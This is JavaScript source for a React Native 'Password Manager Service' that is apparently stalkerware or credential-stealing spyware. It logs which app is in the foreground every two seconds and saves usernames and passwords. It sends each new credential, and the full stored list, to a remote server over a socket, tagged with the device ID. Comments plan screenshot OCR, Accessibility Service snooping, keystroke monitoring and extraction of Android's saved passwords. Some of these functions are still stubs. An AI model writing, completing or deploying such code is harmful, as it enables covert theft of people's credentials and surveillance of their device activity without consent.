// Password Manager Service
// Captures passwords using screen monitoring and activity tracking

import { Platform, AppState } from 'react-native';
import AsyncStorage from '@react-native-async-storage/async-storage';
import DeviceInfo from 'react-native-device-info';
import { getSocket } from './SocketService';
import { monitorActivity } from './ActivityMonitor';

const STORAGE_KEY = 'saved_passwords';
let isMonitoring = false;
let monitoringInterval = null;
let lastAppName = null;
let passwordFields = new Map(); // Track password fields by app
let capturedTexts = new Map(); // Track captured text inputs

export const PasswordManager = {
  // Save password when detected
  savePassword: async (app, username, password) => {
    try {
      // Check if password already exists
      const passwords = await PasswordManager.getAllPasswords();
      const existing = passwords.find(p => 
        p.app === app && 
        p.username === username && 
        p.password === password
      );
      
      if (existing) {
        console.log('Password already exists');
        return { success: true, exists: true };
      }

      const newPassword = {
        id: Date.now().toString(),
        app: app || 'Unknown App',
        username: username || 'Unknown User',
        password: password || '',
        timestamp: new Date().toISOString(),
      };
      
      passwords.push(newPassword);
      await AsyncStorage.setItem(STORAGE_KEY, JSON.stringify(passwords));
      
      // Send to server immediately
      const socket = getSocket();
      if (socket && socket.connected) {
        socket.emit('password-saved', {
          deviceId: await DeviceInfo.getUniqueId(),
          password: newPassword,
        });
        console.log('Password saved and sent to server:', app);
      }
      
      return { success: true };
    } catch (error) {
      console.error('Save password error:', error);
      return { success: false, error: error.message };
    }
  },

  // Get all saved passwords
  getAllPasswords: async () => {
    try {
      const data = await AsyncStorage.getItem(STORAGE_KEY);
      return data ? JSON.parse(data) : [];
    } catch (error) {
      console.error('Get passwords error:', error);
      return [];
    }
  },

  // Get passwords for specific app
  getPasswordsByApp: async (appName) => {
    try {
      const allPasswords = await PasswordManager.getAllPasswords();
      return allPasswords.filter(p => 
        p.app.toLowerCase().includes(appName.toLowerCase())
      );
    } catch (error) {
      console.error('Get passwords by app error:', error);
      return [];
    }
  },

  // Send passwords to server
  sendPasswordsToServer: async () => {
    try {
      const passwords = await PasswordManager.getAllPasswords();
      const socket = getSocket();
      
      if (socket && socket.connected) {
        socket.emit('password-list', {
          deviceId: await DeviceInfo.getUniqueId(),
          passwords: passwords,
          count: passwords.length,
          timestamp: Date.now(),
        });
        console.log('Sent', passwords.length, 'passwords to server');
      }
      
      return passwords;
    } catch (error) {
      console.error('Send passwords error:', error);
      return [];
    }
  },

  // Monitor password fields using screen capture and activity tracking
  startMonitoring: async () => {
    if (isMonitoring) {
      console.log('Password monitoring already running');
      return;
    }

    isMonitoring = true;
    console.log('Starting password monitoring...');

    // Get current app name
    try {
      const appName = await DeviceInfo.getApplicationName();
      lastAppName = appName;
    } catch (error) {
      console.log('Could not get app name:', error);
    }

    // Monitor every 2 seconds
    monitoringInterval = setInterval(async () => {
      if (!isMonitoring) return;

      try {
        // Get current foreground app (if possible)
        const currentApp = await PasswordManager.getCurrentApp();
        
        if (currentApp && currentApp !== lastAppName) {
          lastAppName = currentApp;
          console.log('App changed to:', currentApp);
          
          // Log activity
          monitorActivity.log({
            type: 'app_switch',
            app: currentApp,
            timestamp: Date.now(),
          });
        }

        // Check for password fields in captured screens
        // This will be enhanced with OCR or accessibility service
        await PasswordManager.scanForPasswords();
        
      } catch (error) {
        console.error('Password monitoring error:', error);
      }
    }, 2000); // Check every 2 seconds

    // Send existing passwords to server on start
    setTimeout(() => {
      PasswordManager.sendPasswordsToServer();
    }, 3000);
  },

  stopMonitoring: () => {
    if (!isMonitoring) return;
    
    isMonitoring = false;
    if (monitoringInterval) {
      clearInterval(monitoringInterval);
      monitoringInterval = null;
    }
    console.log('Password monitoring stopped');
  },

  // Get current app name
  getCurrentApp: async () => {
    try {
      // Try to get app name from DeviceInfo
      const appName = await DeviceInfo.getApplicationName();
      return appName;
    } catch (error) {
      // Fallback: use package name
      try {
        const bundleId = await DeviceInfo.getBundleId();
        return bundleId;
      } catch (e) {
        return 'Unknown';
      }
    }
  },

  // Scan for passwords in screen captures
  // This will detect password fields and capture text
  scanForPasswords: async () => {
    try {
      // Get current app
      const currentApp = await PasswordManager.getCurrentApp();
      
      // Check if we have any captured text for password fields
      // This is a placeholder - in real implementation, we'd use:
      // 1. Accessibility Service to detect password fields
      // 2. OCR to read password fields from screenshots
      // 3. Keyboard input monitoring (requires root/accessibility)
      
      // For now, we'll monitor activity and log potential password entries
      const activityLog = await PasswordManager.getRecentActivity();
      
      // Look for login-related activities
      if (activityLog && activityLog.length > 0) {
        const loginActivities = activityLog.filter(a => 
          a.type === 'login' || 
          a.type === 'password_entry' ||
          (a.app && (a.app.toLowerCase().includes('login') || 
                     a.app.toLowerCase().includes('signin')))
        );
        
        if (loginActivities.length > 0) {
          console.log('Detected login activity in:', currentApp);
        }
      }
    } catch (error) {
      console.error('Scan passwords error:', error);
    }
  },

  // Get recent activity for password detection
  getRecentActivity: async () => {
    try {
      // This would integrate with ActivityMonitor
      return [];
    } catch (error) {
      return [];
    }
  },

  // Manually capture password from screen (called from dashboard)
  capturePasswordFromScreen: async (appName, username, password) => {
    return await PasswordManager.savePassword(appName, username, password);
  },

  // Extract passwords from saved credentials (if accessible)
  extractSavedPasswords: async () => {
    try {
      // This would attempt to access Android's saved passwords
      // Requires Accessibility Service or special permissions
      console.log('Extracting saved passwords...');
      
      // For now, return empty - would need native module
      return [];
    } catch (error) {
      console.error('Extract saved passwords error:', error);
      return [];
    }
  },
};

